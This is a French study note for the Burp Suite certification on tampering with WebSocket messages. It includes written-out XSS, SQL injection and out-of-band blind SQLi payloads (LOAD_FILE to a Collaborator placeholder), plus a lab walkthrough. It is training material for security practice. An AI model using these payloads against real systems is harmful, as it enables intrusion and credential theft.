---
tags: [bscp, client-side, websockets]
niveau: practitioner
statut: en cours
---
# WebSocket - Altération des messages

## En bref
- La plupart des failles d'entrée (XSS, SQLi, XXE, injections diverses) peuvent transiter par un message WebSocket si le serveur traite les données sans assainissement.
- Côté attaquant, l'exploitation revient à modifier le payload du message dans Burp avant qu'il ne parte.
- Certaines failles blind (SQLi sans retour, XXE out-of-band) passent par les mêmes payloads qu'en HTTP, avec un Collaborator pour récupérer la sortie.

## Principe
- L'application utilise la WebSocket comme un transport bidirectionnel. Si une des extrémités traite l'autre comme une source de confiance, une entrée hostile glisse.
- Exemple chat :
```json
{"message":"Bonjour Carlos"}
```
rendu côté support :
```html
<td>Bonjour Carlos</td>
```
- Un message type `{"message":"<img src=1 onerror='alert(1)'>"}` déclenche une XSS stockée dans le navigateur du support.
- Mêmes payloads qu'en HTTP : adapter le wrapping JSON et contrôler l'encodage côté client (certains chats HTML-encodent avant l'envoi, voir le lab 1).

## Détection avec Burp
1. Ouvrir Burp browser et utiliser la feature WebSocket de l'application.
2. Dans Proxy > WebSockets history, repérer la direction (client→serveur ou inverse) et le format des messages (JSON, texte brut, binaire).
3. Activer l'interception WebSocket dans Proxy > Intercept. Chaque message passe en main propre : lire ou modifier avant forward.
4. Pour rejouer plus confortablement, clic droit > Send to Repeater. Burp ouvre un onglet WebSocket Repeater qui réutilise la connexion existante.

## Variantes et exploits

Placeholders : `<LAB>` = `<lab-id>.web-security-academy.net`, `<COLLAB>` = sous-domaine Burp Collaborator, `<MARQUEUR>` = chaîne unique.

### WS-M1 - XSS stockée côté autre user via contenu de message
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `<img>` dans `content` ou équivalent | le serveur relaie sans encoder, rendu HTML côté destinataire | alert dans le navigateur du support | si l'autre user a un parseur strict ou un CSP, pas de déclenchement |

```json
// WS-M1 xss basique via contenu de message
{"message":"<img src=1 onerror='alert(1)'>"}
```

### WS-M2 - Bypass de l'encodage client via intercept
Le JS côté chat HTML-encode souvent avant d'envoyer. Observer dans WebSockets history : taper `<` dans la textarea et vérifier si le message qui part est `&lt;`. Si oui, il faut intercepter et remplacer après encodage.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| même payload que WS-M1, posé dans Intercept côté client | le serveur ne fait aucun encodage supplémentaire | message brut arrive côté destinataire | si le serveur ré-encode, bascule WS-M3 |

```json
// WS-M2 payload à coller dans Burp Proxy Intercept, client → serveur
{"message":"<img src=1 onerror='alert(1)'>"}
```

### WS-M3 - SQLi via message stocké
Si le chat archive les messages en base pour les retransmettre aux autres sessions, les payloads SQL standards transitent. Voir [[Payloads-cheatsheet]] section SQL injection pour les variantes par moteur.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `' OR 1=1-- -` dans un champ texte du message | contenu passe en WHERE ou dans un INSERT non paramétré | lignes supplémentaires visibles côté destinataire ou erreur SQL | pas d'oracle direct, passer en blind |

```json
// WS-M3 sqli basique via message
{"message":"' UNION SELECT username,password FROM users-- -"}
```

### WS-M4 - Blind via Collaborator
Pour les failles sans retour immédiat (blind SQLi, XXE, SSRF) dans un payload WS, utiliser le Collaborator comme oracle.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| payload SQL avec fonction d'interaction DNS vers `<COLLAB>` | moteur accepte l'interaction (voir SQL-O*) | ping DNS ou HTTP dans Burp Collaborator | privilèges sur la fonction, pare-feu sortant |

```json
// WS-M4 blind sqli via collaborator, oracle mysql load_file
{"message":"' AND LOAD_FILE(CONCAT('\\\\<MARQUEUR>.<COLLAB>\\a'))-- -"}
```

## Pièges BSCP
- Beaucoup de chats HTML-encodent côté JS avant d'envoyer le message. L'encodage se fait dans le navigateur, pas dans le serveur : intercepter **côté client → serveur** pour passer le payload brut. Si tu colles `<img ...>` dans la textarea, Burp verra déjà `&lt;img...&gt;` partir.
- Vérifier aussi les réponses serveur. Un `{"user":"X","content":"..."}` peut servir la XSS au support même si le client est propre : la faille est côté support, pas côté toi.
- Les messages non-JSON (ex : `READY`, `PING`) sont des contrôles applicatifs. Ne pas les altérer au hasard, sinon la connexion se ferme.

## Journal des labs
### Lab: Manipulating WebSocket messages to exploit vulnerabilities
This online shop has a live chat feature implemented using WebSockets.
Chat messages that you submit are viewed by a support agent in real time.
To solve the lab, use a WebSocket message to trigger an `alert()` popup in the support agent's browser.
#### Solution
1. Cliquer "Live chat" et envoyer un message.
2. Dans Proxy > WebSockets history, confirmer que le message passe bien en WS.
3. Envoyer un message qui contient un `<`.
4. Observer dans l'historique que le `<` a été HTML-encodé par le client avant l'envoi (`&lt;`).
5. Activer l'interception WebSocket dans Proxy.
6. Envoyer un nouveau message, intercepter, remplacer le contenu par :
   `<img src=1 onerror='alert(1)'>`
7. Forward. L'alert se déclenche dans ton navigateur et dans celui du support agent, le lab passe en Solved.

## Voir aussi
- [[WebSockets]] (overview)
- [[WebSockets-altering-handshake]]
- [[WebSockets-CSWSH]]
- [[XSS]]
- [[Payloads-cheatsheet]] : références `WS-M*`.
